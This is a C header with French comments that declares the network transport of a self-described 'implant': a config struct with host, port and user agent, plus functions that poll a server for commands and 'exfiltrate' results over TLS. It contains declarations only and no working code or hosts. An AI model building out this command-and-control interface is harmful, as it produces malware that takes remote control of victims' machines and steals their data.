#ifndef IMPLANT_TRANSPORT_H
#define IMPLANT_TRANSPORT_H

#include <stddef.h>
#include <stdint.h>
#include <stdbool.h>

typedef struct {
    const wchar_t* host;
    uint16_t port;
    const wchar_t* user_agent;
    uint32_t timeout_ms;
    bool verify_tls;
} TransportConfig;

/* Initialise les ressources de transport sécurisé (TLS). */
bool Transport_Init(const TransportConfig* config);

/* Récupère une instruction depuis le serveur via le canal chiffré. */
bool Transport_PollCommand(const wchar_t* path, char* out_cmd, size_t out_cmd_size);

/* Exfiltre un résultat structuré vers le serveur via le canal chiffré. */
bool Transport_SendResult(const wchar_t* path, const char* task_id, const char* payload);

/* Libère les handles et ressources réseau. */
void Transport_Cleanup(void);

#endif /* IMPLANT_TRANSPORT_H */
